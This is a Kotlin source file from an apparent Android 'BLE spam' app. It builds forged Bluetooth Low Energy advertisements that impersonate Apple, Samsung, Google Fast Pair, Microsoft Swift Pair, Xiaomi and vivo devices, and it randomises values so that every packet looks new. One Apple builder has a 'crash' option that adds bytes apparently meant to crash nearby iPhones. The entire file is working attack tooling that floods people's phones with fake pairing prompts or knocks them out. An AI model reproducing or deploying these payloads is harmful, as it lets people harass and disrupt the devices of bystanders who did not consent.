package com.shishirip.blespam.ble

import android.bluetooth.le.AdvertiseData
import android.os.ParcelUuid
import com.shishirip.blespam.ble.Hex.byte
import com.shishirip.blespam.ble.Hex.bytes
import com.shishirip.blespam.ble.Hex.nextInt
import com.shishirip.blespam.ble.Hex.randomHex
import com.shishirip.blespam.ble.Hex.word
import java.io.ByteArrayOutputStream
import java.util.UUID

/**
 * Builders for every advertisement this app is able to emit.
 *
 * Each builder returns a ready to broadcast [AdvertiseData]; nothing here keeps
 * state, so payloads can be regenerated for every single packet.
 */
object Payloads {

    // ---------------------------------------------------------------- Apple

    private const val APPLE_COMPANY = 0x004C
    private const val PROXIMITY_TYPE = "07"
    private const val PROXIMITY_LENGTH = "19"
    private const val PROXIMITY_STATUS = "55"
    private const val ACTION_TYPE = "0F"
    private const val ACTION_LENGTH = "05"
    private const val CLOUD_TYPE = "0D16"
    private const val NEARBY_TYPE = "1015"

    private val appleScanResponse: AdvertiseData by lazy {
        manufacturer(APPLE_COMPANY, "0000000000000000000000000000")
    }

    fun appleScanResponse(): AdvertiseData = appleScanResponse

    private fun earbudCharge(): String = byte((nextInt(10) shl 4) + nextInt(10))

    private fun caseCharge(): String = byte(((nextInt(8) % 8) shl 4) + (nextInt(10) % 10))

    private fun lidCounter(): String = byte(nextInt(256))

    fun appleProximityPair(hardware: AppleData.Hardware): AdvertiseData {
        val hex = buildString {
            append(PROXIMITY_TYPE)
            append(PROXIMITY_LENGTH)
            append(hardware.id)
            append(hardware.colors.random())
            append(earbudCharge())
            append(caseCharge())
            append(lidCounter())
            append(PROXIMITY_STATUS)
        }
        return manufacturer(APPLE_COMPANY, hex)
    }

    fun appleNotYourDevice(hardware: AppleData.Hardware): AdvertiseData {
        val isTracker = hardware.name in AppleData.airTags
        val prefix = if (isTracker) "05" else "01"
        val color = if (prefix == "01") hardware.colors.random() else "00"
        val hex = buildString {
            append(PROXIMITY_TYPE)
            append(PROXIMITY_LENGTH)
            append(prefix)
            append(hardware.id)
            append(PROXIMITY_STATUS)
            append(earbudCharge())
            append(caseCharge())
            append(lidCounter())
            append(color)
            append("00")
            append(randomHex(16))
        }
        return manufacturer(APPLE_COMPANY, hex)
    }

    fun appleNearbyAction(action: AppleData.Action, crash: Boolean): AdvertiseData {
        var flag = "C0"
        when (action.id) {
            "21" -> flag = "40"
            "20" -> if (nextInt(2) == 0) flag = "BF"
            "09" -> if (nextInt(2) == 0) flag = "40"
        }
        val hex = buildString {
            append(ACTION_TYPE)
            append(ACTION_LENGTH)
            append(flag)
            append(action.id)
            append(randomHex(3))
            if (crash) {
                append("000010")
                append(randomHex(3))
            }
        }
        return manufacturer(APPLE_COMPANY, hex)
    }

    fun appleCloudService(service: AppleData.Service): AdvertiseData =
        manufacturer(APPLE_COMPANY, CLOUD_TYPE + service.id + randomHex(20))

    fun appleNearbyInfo(service: AppleData.Service): AdvertiseData =
        manufacturer(APPLE_COMPANY, NEARBY_TYPE + service.id + byte(nextInt(256)) + randomHex(18))

    // ------------------------------------------------------------- Samsung

    private const val SAMSUNG_COMPANY = 0x0075
    private const val WATCH_PREFIX = "010002000101FF000043"
    private const val EARBUD_PREFIX = "42098102141503210109"
    private const val EARBUD_SUFFIX = "063C948E00000000C700"

    private val samsungScanResponse: AdvertiseData by lazy {
        manufacturer(SAMSUNG_COMPANY, "0000000000000000000000000000")
    }

    fun samsungScanResponse(): AdvertiseData = samsungScanResponse

    fun samsungWatch(unit: SamsungData.Unit): AdvertiseData =
        manufacturer(SAMSUNG_COMPANY, WATCH_PREFIX + unit.id)

    fun samsungEarbuds(unit: SamsungData.Unit): AdvertiseData {
        val id = unit.id
        val hex = EARBUD_PREFIX + id.take(4) + "01" + id.drop(4) + EARBUD_SUFFIX
        return manufacturer(SAMSUNG_COMPANY, hex)
    }

    // ----------------------------------------------------------- Fast Pair

    private val fastPairService: ParcelUuid =
        ParcelUuid(UUID.fromString("0000FE2C-0000-1000-8000-00805F9B34FB"))

    fun fastPair(model: FastPairData.Model): AdvertiseData =
        AdvertiseData.Builder()
            .addServiceData(fastPairService, bytes(model.id))
            .addServiceUuid(fastPairService)
            .setIncludeTxPowerLevel(true)
            .build()

    // ---------------------------------------------------------- Swift Pair

    private const val MICROSOFT_COMPANY = 0x0006
    private val headsetHeader = byteArrayOf(
        0x03, 0x01, 0x80.toByte(),
        0xD7.toByte(), 0x2F, 0xD2.toByte(),
        0xF4.toByte(), 0x61, 0xE4.toByte(),
        0x04, 0x04, 0x00
    )

    fun swiftPairDevice(name: String, extended: Boolean): AdvertiseData {
        val out = ByteArrayOutputStream()
        out.write(byteArrayOf(0x03, 0x00, 0x80.toByte()))
        out.write((if (extended) name else name.take(24)).toByteArray(Charsets.UTF_8))
        return AdvertiseData.Builder()
            .addManufacturerData(MICROSOFT_COMPANY, out.toByteArray())
            .build()
    }

    fun swiftPairHeadset(name: String, extended: Boolean): AdvertiseData {
        val out = ByteArrayOutputStream()
        out.write(headsetHeader)
        out.write((if (extended) name else name.take(18)).toByteArray(Charsets.UTF_8))
        return AdvertiseData.Builder()
            .addManufacturerData(MICROSOFT_COMPANY, out.toByteArray())
            .build()
    }

    // -------------------------------------------------------------- Xiaomi

    private const val XIAOMI_COMPANY = 0x038F
    private const val XIAOMI_PREFIX = "160120"
    private const val XIAOMI_MIDDLE = "170A00000000885011B1FF"
    private const val XIAOMI_SUFFIX = "000000000000"

    fun xiaomiQuickConnect(): AdvertiseData {
        val first = "A1"
        val second = if (nextInt(2) == 0) "42" else "4E"
        val value = word(0x0320 + nextInt(0x0350 - 0x0320 + 1))
        val hex = (XIAOMI_PREFIX + first + second + XIAOMI_MIDDLE + value + XIAOMI_SUFFIX).uppercase()
        return manufacturer(XIAOMI_COMPANY, hex)
    }

    // ---------------------------------------------------------------- vivo

    private const val VIVO_COMPANY = 0x0837

    val vivoTwsService: ParcelUuid =
        ParcelUuid(UUID.fromString("00008486-0000-1000-8000-00805F9B34FB"))

    val vivoHidService: ParcelUuid =
        ParcelUuid(UUID.fromString("00001812-0000-1000-8000-00805F9B34FB"))

    fun vivoEarbuds(modelId: Int): AdvertiseData {
        val payload = ByteArray(18)
        payload[0] = 0x08
        payload[1] = 0x02
        payload[8] = 0x0B
        payload[9] = (10 + nextInt(91)).toByte()
        payload[10] = (10 + nextInt(91)).toByte()
        payload[11] = (10 + nextInt(91)).toByte()
        payload[12] = 0x00
        if (modelId in 0..254) {
            payload[13] = modelId.toByte()
            payload[14] = nextInt(256).toByte()
            payload[15] = nextInt(256).toByte()
            payload[16] = nextInt(256).toByte()
            payload[17] = nextInt(256).toByte()
        } else {
            payload[13] = 0xFF.toByte()
            payload[14] = nextInt(256).toByte()
            payload[15] = nextInt(256).toByte()
            payload[16] = (modelId and 0xFF).toByte()
            payload[17] = ((modelId shr 8) and 0xFF).toByte()
        }
        return AdvertiseData.Builder()
            .addManufacturerData(VIVO_COMPANY, payload)
            .addServiceUuid(vivoTwsService)
            .build()
    }

    fun vivoGamepad(): AdvertiseData =
        AdvertiseData.Builder()
            .addServiceUuid(vivoHidService)
            .setIncludeDeviceName(true)
            .build()

    // ------------------------------------------------------------- shared

    private fun manufacturer(company: Int, hex: String): AdvertiseData =
        AdvertiseData.Builder()
            .addManufacturerData(company, bytes(hex))
            .build()
}
